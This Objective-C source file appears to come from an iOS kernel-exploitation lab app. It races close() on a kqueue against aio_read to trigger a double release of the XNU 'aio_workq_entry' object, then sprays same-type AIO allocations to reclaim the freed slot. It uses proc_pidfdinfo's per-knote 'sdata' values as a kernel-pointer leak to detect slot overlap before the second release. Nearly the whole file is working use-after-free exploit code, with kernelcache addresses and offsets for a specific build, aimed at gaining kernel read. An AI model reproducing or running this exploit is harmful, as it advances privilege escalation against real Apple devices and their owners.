//
//  P205AioReclaimAlias.m — AIO `aio_workq_entry` double-release: IN-TYPE reclaim + kqext_sdata oracle.
//
//  Mechanism facts (verified on 23F77 kernelcache, note 297 §J):
//    - `aio_workq_entry` (`awe`) is a 0xb8-byte struct in the PER-SITE kalloc_type zone
//      `site.aio_workq_entry` (0xc0-byte slots) -> CROSS-TYPE sprays (NECP, OSData, kmsg) cannot
//      reclaim a freed `awe` slot. ONLY new `awe` allocations (aio_read / lio_listio) reclaim it.
//    - `awe+0x2c` is `os_refcnt` initialized to 1 by the constructor (0xfffffff00a286f80).
//      The release path (0xfffffff00a285fe8) decrements it: old==1 -> free routine 0xfffffff00a285e94
//      (panics only if enqueued: [awe+8]/[awe+0x18] != 0); old==0 -> os_refcnt underflow panic.
//    - `t8`/`aio_uaf` trigger: an `aiocb` is reused while a closer thread races close(kq) on the
//      kqueue fd named in sigev_signo; on EAGAIN the request's `awe` is released, while knote state
//      survives on the kqueue reachable via the dup'd fd `keep`. `close(keep)` later drains that
//      knote and performs the SECOND release.
//    - `proc_pidfdinfo(getpid(), kq_fd, PROC_PIDFDKQUEUE_EXTINFO=9, ...)` (from P063) echoes per-knote
//      `sdata` (a kernel pointer in the `awe` neighborhood / object) and `udata`. Used here READ-ONLY
//      to (a) log the exact `sdata` values on `keep` immediately BEFORE `close(keep)`, so any
//      subsequent panic's `rc` can be compared to logged addresses, and (b) detect slot overlap
//      between stale knotes on `keep` and fresh in-type `awe` spray knotes BEFORE `close(keep)`.
//
//  ARM LAW: Stage 1 (the race) requires Documents/p205_arm.txt AND absence of p205_noarm.txt.
//  One tap per force-quit. hasKread is NO by construction (never reads/writes kernel addresses;
//  proc_pidfdinfo on our own kqueue fds is an Apple-provided API). Log: Documents/p205_aio_log.txt.
//

#import "P205AioReclaimAlias.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <aio.h>
#import <errno.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <pthread.h>
#import <signal.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <sys/event.h>
#import <sys/stat.h>
#import <sys/syscall.h>
#import <unistd.h>

#ifndef SIGEV_KEVENT
#define SIGEV_KEVENT 4
#endif
#ifndef PROC_PIDFDKQUEUE_EXTINFO
#define PROC_PIDFDKQUEUE_EXTINFO 9
#endif
#ifndef SYS_aio_read
#define SYS_aio_read 281
#endif

extern int proc_pidfdinfo(int pid, int fd, int flavor, void *buffer, int buffersize);

#define P205_BUILD @"p205-aio-intype-reclaim-sdata-v1"

struct p205_kevent_qos {
    uint64_t ident;
    int16_t filter;
    uint16_t flags;
    int32_t qos;
    uint64_t udata;
    uint32_t fflags;
    uint32_t xflags;
    int64_t data;
    uint64_t ext[4];
};

struct p205_kqext {
    struct p205_kevent_qos kev;
    uint64_t sdata;
    int status;
    int sfflags;
    uint64_t reserved[2];
};

static int g_p205_lfd = -1;
static void p205_log(NSString *s) {
    if (!s) return;
    const char *c = s.UTF8String;
    if (g_p205_lfd >= 0 && c) {
        write(g_p205_lfd, c, strlen(c));
        write(g_p205_lfd, "\n", 1);
        fsync(g_p205_lfd);   /* survives a kernel panic right after this line */
    }
}

static void p205_pin(int tag) {
    thread_t t = mach_thread_self();
    thread_affinity_policy_data_t p = { .affinity_tag = tag };
    thread_policy_set(t, THREAD_AFFINITY_POLICY, (thread_policy_t)&p, THREAD_AFFINITY_POLICY_COUNT);
    mach_port_deallocate(mach_task_self(), t);
}

/* Read-only kqext_sdata harvest on ONE fd. Returns count of EVFILT_AIO (-3) knotes with kernel sdata.
 * Writes up to maxOut sdata values and up to maxOut udata tags. */
static int p205_harvest_sdata(int kqfd, uint64_t *outSdata, uint64_t *outUdata, int maxOut, int *totalKev) {
    if (kqfd < 0) return 0;
    enum { CAP = 128 };
    struct p205_kqext infos[CAP];
    memset(infos, 0, sizeof(infos));
    errno = 0;
    int ret = proc_pidfdinfo(getpid(), kqfd, PROC_PIDFDKQUEUE_EXTINFO, infos, (int)sizeof(infos));
    if (ret <= 0) { if (totalKev) *totalKev = 0; return 0; }
    int count = ret;
    if (count > CAP) count = CAP;
    int n = 0, tot = 0;
    for (int i = 0; i < count; i++) {
        if (infos[i].kev.filter != -3) continue;
        tot++;
        uint64_t sd = infos[i].sdata;
        if (sd >= 0xffff000000000000ULL) {
            if (outSdata && n < maxOut) {
                outSdata[n] = sd;
                if (outUdata) outUdata[n] = infos[i].kev.udata;
            }
            n++;
        }
    }
    if (totalKev) *totalKev = tot;
    return n > maxOut ? maxOut : n;
}

static int p205_do_aio_read(struct aiocb *cb) {
    errno = 0;
    int rc = aio_read(cb);
    if (rc != 0 && errno == EINVAL) {
        errno = 0;
        rc = (int)syscall(SYS_aio_read, cb);
    }
    return rc;
}

static void p205_fill_file_cb(struct aiocb *cb, int fd, void *buf, size_t nb, int sigev, int kq, uint64_t tag) {
    memset(cb, 0, sizeof(*cb));
    cb->aio_fildes = fd;
    cb->aio_buf = buf;
    cb->aio_nbytes = nb;
    cb->aio_offset = 0;
    cb->aio_sigevent.sigev_notify = sigev;
    if (sigev == SIGEV_KEVENT) {
        cb->aio_sigevent.sigev_signo = kq;   /* Darwin: kqueue fd goes in sigev_signo */
        cb->aio_sigevent.sigev_value.sival_ptr = (void *)(uintptr_t)tag;
    }
}

/* Safe non-blocking reap: never calls aio_return on an in-progress request. */
static void p205_reap_safe(struct aiocb *cb, int fd) {
    (void)aio_cancel(fd, cb);
    int e = EINPROGRESS;
    for (int i = 0; i < 200; i++) {
        errno = 0;
        e = aio_error(cb);
        if (e != EINPROGRESS) break;
        usleep(100);
    }
    if (e != EINPROGRESS && e != EINVAL) (void)aio_return(cb);
}

static volatile int g_p205_closer_go = 0;
static volatile int g_p205_closer_done = 0;
static volatile int g_p205_closer_stop = 0;
static volatile int g_p205_target_fd = -1;

static void *p205_closer_fn(void *unused) {
    (void)unused;
    p205_pin(3);
    for (;;) {
        if (g_p205_closer_stop) return NULL;
        if (g_p205_closer_go) {
            int fd = g_p205_target_fd;
            if (fd >= 0) {
                close(fd);
                g_p205_closer_go = 0;
                __sync_add_and_fetch(&g_p205_closer_done, 1);
            }
        }
    }
}

@implementation P205AioReclaimAlias

+ (NSString *)tap {
    static BOOL s_ranOnce = NO;
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"/tmp";
    NSString *lp = [docs stringByAppendingPathComponent:@"p205_aio_log.txt"];
    int lfd = open(lp.fileSystemRepresentation, O_CREAT | O_TRUNC | O_WRONLY, 0644);
    g_p205_lfd = lfd;
    p205_log([NSString stringWithFormat:@"=== p205 session %@ BUILD %@ ===", LabLocalMilitaryNow() ?: @"?", P205_BUILD]);
    p205_log([NSString stringWithFormat:@"machine %@  os %@", [LabDeviceProfile machine] ?: @"?", [LabDeviceProfile osversion] ?: @"?"]);
    p205_log(@"AIO in-type reclaim + kqext_sdata oracle (clean-room from binary RE + our P063/p099 lineages). One tap per force-quit. hasKread stays NO (reads only our own kqueue info via proc_pidfdinfo).");

    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *armPath = [docs stringByAppendingPathComponent:@"p205_arm.txt"];
    NSString *killPath = [docs stringByAppendingPathComponent:@"p205_noarm.txt"];
    BOOL killSw = [fm fileExistsAtPath:killPath];
    BOOL arm = !killSw && [fm fileExistsAtPath:armPath];

    /* Backing regular file (128 KB, fsync'd) — regular files complete quickly (no FIFO hang risk). */
    NSString *fp = [docs stringByAppendingPathComponent:@"p205_backing.bin"];
    int file = open(fp.fileSystemRepresentation, O_CREAT | O_RDWR | O_TRUNC, 0644);
    if (file < 0) { p205_log([NSString stringWithFormat:@"STOP backing open errno=%d", errno]); if (lfd >= 0) close(lfd); return @"p205: backing open failed"; }
    uint8_t *wbuf = malloc(131072);
    if (wbuf) { memset(wbuf, 0x61, 131072); if (write(file, wbuf, 131072) != 131072) {} fsync(file); }
    void *rbuf = malloc(4096);
    if (rbuf) memset(rbuf, 0, 4096);

    /* ---- S0: read-only oracle validation on a live kqueue (always runs, safe) ---- */
    int kq0 = kqueue();
    if (kq0 < 0) {
        p205_log([NSString stringWithFormat:@"STOP kqueue() failed errno=%d", errno]);
        close(file); if (lfd >= 0) close(lfd); return @"p205: kqueue failed";
    }
    struct aiocb *cb0 = calloc(1, sizeof(struct aiocb));
    uint64_t tag0 = 0xD205000000000001ULL;
    p205_fill_file_cb(cb0, file, rbuf, 64, SIGEV_KEVENT, kq0, tag0);
    int rc0 = p205_do_aio_read(cb0);
    int err0 = errno;
    usleep(60000);
    uint64_t sd0[64], ud0[64];
    int n0 = p205_harvest_sdata(kq0, sd0, ud0, 64, NULL);
    p205_log([NSString stringWithFormat:@"[S0] oracle check: aio_read rc=%d err=%d, EVFILT_AIO knotes with kernel sdata = %d", rc0, err0, n0]);
    for (int i = 0; i < n0 && i < 4; i++) {
        p205_log([NSString stringWithFormat:@"   knote udata=0x%llx sdata=0x%llx %@", (unsigned long long)ud0[i], (unsigned long long)sd0[i],
                  ud0[i] == tag0 ? @"<-- OUR TAG echoed" : @""]);
    }
    p205_log([NSString stringWithFormat:@"[S0] verdict: %@ (sdata is the kernel pointer echoed per EVFILT_AIO knote via proc_pidfdinfo; read-only).",
              n0 > 0 ? @"ORACLE LIVE" : @"no sdata on this kqueue (knotes already drained or no sdata exposed)"]);
    if (cb0) { p205_reap_safe(cb0, file); free(cb0); }
    close(kq0);

    if (killSw) {
        p205_log(@"p205_noarm.txt PRESENT — Stage 1 skipped per kill-switch law. hasKread=NO.");
        close(file); free(wbuf); free(rbuf);
        if (lfd >= 0) close(lfd);
        return @"p205: unarmed/kill-switch (Stage S0 oracle above)";
    }
    if (!arm) {
        p205_log(@"[gate] p205_arm.txt ABSENT — Stage 1 (race + in-type reclaim) not run. Arm via Armory/p205_arm.txt and force-quit before tapping. hasKread=NO.");
        close(file); free(wbuf); free(rbuf);
        if (lfd >= 0) close(lfd);
        return @"p205: unarmed S0 done (p205_arm.txt needed for Stage 1)";
    }
    if (s_ranOnce) {
        p205_log(@"ALREADY RAN THIS PROCESS — one tap per force-quit law. Force-quit and relaunch to re-tap.");
        close(file); free(wbuf); free(rbuf);
        if (lfd >= 0) close(lfd);
        return @"p205: already ran this process — force-quit first";
    }
    s_ranOnce = YES;

    /* ---- S1: race -> (EAGAIN) -> in-type `awe` spray BEFORE close(keep) -> overlap test -> second put ---- */
    p205_pin(7);
    pthread_t closer;
    g_p205_closer_stop = 0;
    if (pthread_create(&closer, NULL, p205_closer_fn, NULL) != 0) {
        p205_log(@"STOP closer thread create failed");
        close(file); free(wbuf); free(rbuf); if (lfd >= 0) close(lfd);
        return @"p205: closer create failed";
    }

    struct aiocb *occ = calloc(1, sizeof(struct aiocb));
    
    int rounds = 24;
    int hitsEAGAIN = 0, overlapRounds = 0;
    BOOL stopClean = NO;

    for (int r = 0; r < rounds && !stopClean; r++) {
        if ([fm fileExistsAtPath:killPath]) { p205_log([NSString stringWithFormat:@"[S1] p205_noarm.txt created mid-run at round %d — clean stop.", r]); break; }

        /* Occupant entry on the same file, then REUSE `occ` for the kevent race (proven 84530 recipe). */
        p205_fill_file_cb(occ, file, rbuf, 4096, SIGEV_NONE, 0, 0);
        if (p205_do_aio_read(occ) != 0) {
            p205_log([NSString stringWithFormat:@"[r%d] occupant aio_read failed errno=%d (AIO budget consumed by leaks?) — clean stop", r, errno]);
            stopClean = YES; break;
        }

        int kq = kqueue();
        if (kq < 0) { p205_reap_safe(occ, file); continue; }
        int keep = dup(kq);
        if (keep < 0) { close(kq); p205_reap_safe(occ, file); continue; }

        g_p205_closer_go = 0;
        g_p205_closer_done = 0;
        g_p205_target_fd = kq;
        __sync_synchronize();
        g_p205_closer_go = 1;
        /* no sleep here: concurrent close races aio_read; sleeping made close finish first -> EBADF(9) instead of EAGAIN(35) (v1 receipt) */
        p205_fill_file_cb(occ, file, rbuf, 1, SIGEV_KEVENT, kq, 0xD205A1000000ULL | (uint64_t)r);
        int rc = p205_do_aio_read(occ);
        int saved = errno;
        g_p205_closer_go = 0;
        for (int s = 0; s < 1000 && g_p205_closer_done == 0; s++) usleep(100);
        if (g_p205_closer_done == 0 && g_p205_target_fd == kq) {
            g_p205_target_fd = -1;
            close(kq);
        }

        uint64_t oldSd[64], oldUd[64];
        int nOld = p205_harvest_sdata(keep, oldSd, oldUd, 64, NULL);
        p205_log([NSString stringWithFormat:@"[r%d] race rc=%d err=%d knotesWithSdataOnKeep=%d %@%@",
                  r, rc, saved, nOld,
                  nOld > 0 ? @"sdata first=0x" : @"sdata=none",
                  nOld > 0 ? [NSString stringWithFormat:@"%llx", (unsigned long long)oldSd[0]] : @""]);

        if (!(rc != 0 && saved == EAGAIN)) {
            p205_reap_safe(occ, file);
            close(keep);
            continue;
        }
        hitsEAGAIN++;

        /* FIRST PUT (or failed-request cleanup) has run. `keep` still holds any surviving knote state on the kqueue.
         * IN-TYPE RECLAIM: fresh `awe` allocations via aio_read (the ONLY allocations that can claim a freed `awe` slot),
         * tagged per spray kqueue, kept LIVE (not reaped) while we check overlap. */
        enum { SPRAY = 64, SKQ = 16 };
        int skq[SKQ];
        for (int i = 0; i < SKQ; i++) skq[i] = kqueue();
        struct aiocb *scb = calloc(SPRAY, sizeof(struct aiocb));
        int sprayOk = 0, sprayFailErr = 0;
        for (int i = 0; i < SPRAY; i++) {
            int kqi = skq[i % SKQ];
            if (kqi < 0) continue;
            uint64_t tag = 0xD205B2000000ULL | ((uint64_t)r << 16) | (uint64_t)i;
            p205_fill_file_cb(&scb[i], file, (uint8_t *)rbuf + (i % 16) * 16, 16, SIGEV_KEVENT, kqi, tag);
            int src = p205_do_aio_read(&scb[i]);
            if (src == 0) sprayOk++;
            else sprayFailErr = errno;
        }
        usleep(1000);   /* let fast regular-file reads settle */
        uint64_t newSd[256], newUd[256];
        int totalNew = 0;
        for (int i = 0; i < SKQ; i++) {
            uint64_t tSd[64], tUd[64];
            int nn = p205_harvest_sdata(skq[i], tSd, tUd, 64, NULL);
            for (int j = 0; j < nn && totalNew < 256; j++) { newSd[totalNew] = tSd[j]; newUd[totalNew] = tUd[j]; totalNew++; }
        }

        /* Overlap: identical sdata appearing on `keep` knotes AND on spray knotes. */
        int overlaps = 0;
        uint64_t ovVal[16]; uint64_t ovTag[16];
        for (int a = 0; a < nOld; a++) {
            for (int b = 0; b < totalNew; b++) {
                if (oldSd[a] == newSd[b]) {
                    int dup = 0;
                    for (int k = 0; k < overlaps; k++) if (ovVal[k] == oldSd[a]) dup = 1;
                    if (!dup && overlaps < 16) { ovVal[overlaps] = oldSd[a]; ovTag[overlaps] = newUd[b]; overlaps++; }
                }
            }
        }
        /* Also measure how many keep sdata values match ANY spray sdata (same as overlaps) + count old unique */
        p205_log([NSString stringWithFormat:@"[r%d-intype] spray submitted ok=%d/64 failErr=%d, unique spray sdata=%d, keep sdata=%d, OVERLAP=%d",
                  r, sprayOk, sprayFailErr, totalNew, nOld, overlaps]);
        for (int k = 0; k < overlaps; k++) {
            p205_log([NSString stringWithFormat:@"  OVERLAP sdata=0x%llx (new spray knote udata=0x%llx)",
                      (unsigned long long)ovVal[k], (unsigned long long)ovTag[k]]);
        }

        if (overlaps > 0) {
            overlapRounds++;
            /* Re-read `keep` right before the second put so the exact target addresses are on disk. */
            uint64_t preSd[64], preUd[64];
            int nPre = p205_harvest_sdata(keep, preSd, preUd, 64, NULL);
            for (int i = 0; i < nPre && i < 8; i++)
                p205_log([NSString stringWithFormat:@"  PRE-SECOND-PUT keep[%d] udata=0x%llx sdata=0x%llx", i, (unsigned long long)preUd[i], (unsigned long long)preSd[i]]);
            p205_log([NSString stringWithFormat:@"[r%d] SECOND PUT: close(keep=%d) NOW after in-type reclaim overlap (refcount expected 1 on reclaimed slot -> clean 1->0, NOT underflow)", r, keep]);
            close(keep); keep = -1;
            p205_log([NSString stringWithFormat:@"[r%d] SURVIVED close(keep) — slot freed under overlap. hasKread=NO. Stopping cleanly to preserve process (force-quit after reading).", r]);
            /* Deliberately leave spray kqueues and scb structs alone: closing them would release
             * knote refs on the just-freed slot (uncontrolled extra release). Leak until force-quit. */
            stopClean = YES;
            break;
        }

        /* No overlap: log keep sdata right before close(keep) so a panic's `rc` can be matched to a logged sdata. */
        for (int i = 0; i < nOld && i < 4; i++)
            p205_log([NSString stringWithFormat:@"  pre-close r%d keep sdata[%d]=0x%llx", r, i, (unsigned long long)oldSd[i]]);
        /* Reap spray requests BEFORE closing keep so spray allocations do not hold budget (releases their refs on spray awes). */
        int reaped = 0;
        for (int i = 0; i < SPRAY; i++) {
            int e = aio_error(&scb[i]);
            if (e != EINPROGRESS && e != EINVAL) { if (aio_return(&scb[i]) >= 0) reaped++; }
        }
        for (int i = 0; i < SKQ; i++) if (skq[i] >= 0) close(skq[i]);
        free(scb);
        (void)reaped;

        p205_reap_safe(occ, file);
        p205_log([NSString stringWithFormat:@"  closing keep=%d (2nd put, un-overlapped round) — next line proves survival", keep]);
        close(keep); keep = -1;
        p205_log([NSString stringWithFormat:@"  SURVIVED close(keep) r%d (EAGAIN count so far=%d)", r, hitsEAGAIN]);

        if (sprayOk < 4 || sprayFailErr == EAGAIN) {
            p205_log([NSString stringWithFormat:@"[r%d] spray ok only %d (failErr=%d) -> per-process AIO budget exhausted by leaked race entries; stopping before panic-prone dead rounds. Force-quit to release leaked fds.", r, sprayOk, sprayFailErr]);
            stopClean = YES;
        }
    }

    g_p205_closer_stop = 1;
    if (pthread_join(closer, NULL) != 0) { /* detached fallback not needed */ }
    p205_log([NSString stringWithFormat:@"=== p205 SUMMARY: eagainRounds=%d overlapRounds=%d cleanStop=%d ===", hitsEAGAIN, overlapRounds, stopClean]);
    if (overlapRounds == 0) {
        p205_log(@"NO OVERLAP observed this tap. If logs show 'keep sdata' non-zero before close and zero after, that proves knotes on keep STILL reference their sdata across close-free (slot reuse under old knote). If keep sdata is 0 from r0, then the EAGAIN path leaves NO knote on keep's kqueue — meaning the double-release lives inside the failed aio_read + reap path instead, and next probe must tag with close-order.");
    }
    p205_log(@"hasKread=NO (gate stays kread32(kbase)==0xfeedfacf). Log saved to p205_aio_log.txt; sidecar notes only in this log.");
    close(file);
    free(wbuf); free(rbuf); free(occ);
    if (lfd >= 0) close(lfd);
    g_p205_lfd = -1;
    return [NSString stringWithContentsOfFile:lp encoding:NSUTF8StringEncoding error:nil] ?: @"p205 ran (log p205_aio_log.txt)";
}

@end
